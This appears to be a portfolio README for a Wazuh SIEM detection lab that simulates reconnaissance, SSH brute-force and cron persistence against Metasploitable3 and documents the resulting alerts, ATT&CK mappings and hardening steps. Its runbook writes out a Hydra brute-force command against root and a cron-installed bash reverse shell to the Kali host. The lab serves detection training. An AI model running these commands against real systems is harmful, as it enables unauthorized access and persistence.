# Enterprise SIEM Detection & Incident Triage Lab (Wazuh)

![Wazuh](https://shields.io)
![MITRE ATT&CK](https://shields.io)
![OS](https://shields.io)
![Attacker](https://shields.io)

## Executive Summary
Designed and deployed a three-node virtualized Security Operations Center (SOC) lab using **Wazuh SIEM v4.14.11**, **Kali Linux**, and **Metasploitable3** to simulate, detect, and investigate a multi-stage network intrusion. Across the simulation window, the SIEM ingested **1,193 correlated events**, capturing active network reconnaissance, **328 SSH brute-force authentication attempts**, and unauthorized root scheduled-task persistence via real-time File Integrity Monitoring (FIM).

---

## 1. Lab Architecture & Topology
The environment runs on an isolated VirtualBox NAT Network (`10.0.2.0/24`) with AMD SVM hardware virtualization enabled.

| Role | Hostname / OS | IP Address | Hardware & Configuration |
| :--- | :--- | :--- | :--- |
| **SIEM Manager & Indexer** | `wazuh-server` (Wazuh OVA v4.14.11) | `10.0.2.3` | 8 GB RAM, 4 vCPUs; ingests syslog (`TCP/1514`) and agent enrollment (`TCP/1515`); Web UI at `https://10.0.2.3` |
| **Monitored Endpoint** | `Metasploitable3` (Ubuntu 14.04.6 LTS) | `10.0.2.15` | 2 GB RAM; `wazuh-agent` v4.14.11 (Agent ID `001`) forwarding `/var/log/auth.log` and real-time `syscheck` FIM on `/etc/cron.d` |
| **Adversary Host** | `kali` (Kali Linux 2026.2) | `10.0.2.4` | 4 GB RAM, 2 vCPUs; executed Nmap enumeration, Hydra SSH brute-force, and simulated cron persistence |

### Repository Structure
```text
wazuh-siem-intrusion-detection-lab/
├── README.md
└── screenshots/
    ├── 01-endpoint-enrollment.png
    ├── 02-threat-hunting-dashboard.png
    ├── 03-forensic-document-details.png
    └── 04-fim-cron-persistence.png
```
*(Ensure your four captured screenshots are uploaded to the `screenshots/` directory using the exact filenames above so they render below.)*

---

## 2. Threat Simulation & Detection Telemetry

### Stage 1: Endpoint Enrollment & Baseline Visibility
Deployed the Wazuh agent onto the Linux target (`10.0.2.15`) and verified active heartbeats and log collection within the Wazuh Manager.

![Endpoint Enrollment](screenshots/01-endpoint-enrollment.png)

### Stage 2: Reconnaissance & Credential Brute-Force
From the Kali adversary node (`10.0.2.4`), executed service enumeration (`Nmap`) followed by an automated dictionary attack (`Hydra`) targeting the `root` account over SSH.
* **Total SIEM Events Ingested:** 1,193 hits
* **Authentication Telemetry:** 328 SSH authentication failures (targeting `root`) and 2 legitimate SSH sessions.
* **Alerts Triggered:**
  * **Rule ID `2502` (Level 10):** `syslog: User missed the password more than one time` (`firedtimes: 76`)
  * **Rule ID `5710` / `5763` (Level 10):** `SSHD brute force trying to get access to the system`

![Threat Hunting Dashboard](screenshots/02-threat-hunting-dashboard.png)

#### Raw Forensic Evidence Captured
```log
Dec 8 01:44:59 metasploitable3-ub1404 sshd: PAM 3 more authentication failures; logname= uid=0 euid=0 tty=ssh ruser= rhost=10.0.2.4 user=root
```
* **Log Location:** `/var/log/auth.log`
* **Source IP:** `10.0.2.4`
* **Target Agent:** `001` (`Metasploitable3` / `10.0.2.15`)

![Forensic Document Details](screenshots/03-forensic-document-details.png)

### Stage 3: Scheduled-Task Persistence (Real-Time FIM)
Tuned Wazuh `syscheck` to leverage Linux `inotify` for real-time File Integrity Monitoring on `/etc/cron.d`. Simulated an attacker dropping a reverse-shell cron job (`/etc/cron.d/sys_update_task`), triggering immediate detection with zero scan latency.
* **Alerts Triggered:**
  * **Rule ID `554` / `550` (Level 5 / Level 7):** `File added to the system` & `Integrity checksum changed` on `/etc/cron.d/sys_update_task` under `root`.

![FIM Cron Persistence](screenshots/04-fim-cron-persistence.png)

---

## 3. Framework & Compliance Mappings

### MITRE ATT&CK Mapping

| Tactic | Technique ID | Technique Name | Lab Activity |
| :--- | :--- | :--- | :--- |
| **Discovery** | `T1046` | Network Service Discovery | Nmap service & port scan against `10.0.2.15` |
| **Credential Access** | `T1110.001` | Brute Force: Password Guessing | Hydra SSH dictionary attack targeting `root` |
| **Lateral Movement** | `T1021.004` | Remote Services: SSH | Interactive SSH authentication attempts |
| **Defense Evasion / Privilege** | `T1078` | Valid Accounts | Legitimate vs. unauthorized `root` session baseline |
| **Persistence** | `T1053.003` | Scheduled Task/Job: Cron | Unauthorized cron payload dropped in `/etc/cron.d` |

### Compliance Mappings Observed
* **GDPR:** `IV_35.7.d`, `IV_32.2`
* **GPG13:** `7.8`
* **HIPAA:** `164.312.b`

---

## 4. Reproducibility Runbook

### 1. Agent Deployment on Metasploitable3 (`10.0.2.15`)
```bash
wget --no-check-certificate https://wazuh.com
sudo WAZUH_MANAGER='10.0.2.3' WAZUH_AGENT_NAME='Metasploitable3' dpkg -i ./wazuh-agent_4.14.11-1_amd64.deb
sudo service wazuh-agent start
```

### 2. Enable Real-Time FIM on `/etc/cron.d`
```bash
sudo sed -i 's|<syscheck>|<syscheck>\n    <directories check_all="yes" realtime="yes">/etc/cron.d</directories>|' /var/ossec/etc/ossec.conf
sudo service wazuh-agent restart
```

### 3. Adversary Simulation from Kali (`10.0.2.4`)
```bash
nmap -sV -Pn -T4 10.0.2.15
hydra -l root -P /usr/share/wordlists/metasploit/unix_passwords.txt -t 4 -f ssh://10.0.2.15
```

### 4. Simulated Cron Persistence & Cleanup on Target
```bash
echo "* * * * * root /bin/bash -i >& /dev/tcp/10.0.2.4/4444 0>&1" | sudo tee /etc/cron.d/sys_update_task
sudo rm /etc/cron.d/sys_update_task
```

---

## 5. Containment & Remediation Controls
To harden the target endpoint against the simulated attack chain:
1. **Disable Password Authentication:** Set `PasswordAuthentication no` in `/etc/ssh/sshd_config` to enforce SSH key-based authentication.
2. **Restrict Root Login:** Set `PermitRootLogin no` in `/etc/ssh/sshd_config` to block direct remote `root` access.
3. **Automated Active Response:** Enable Wazuh Active Response (`firewall-drop`) triggered by **Rule ID `5763`** to automatically block offending source IPs after repeated SSH brute-force failures.
4. **Harden Cron Permissions:** Enforce strict `0600 root:root` permissions on `/etc/cron.d` to prevent unauthorized write modifications.
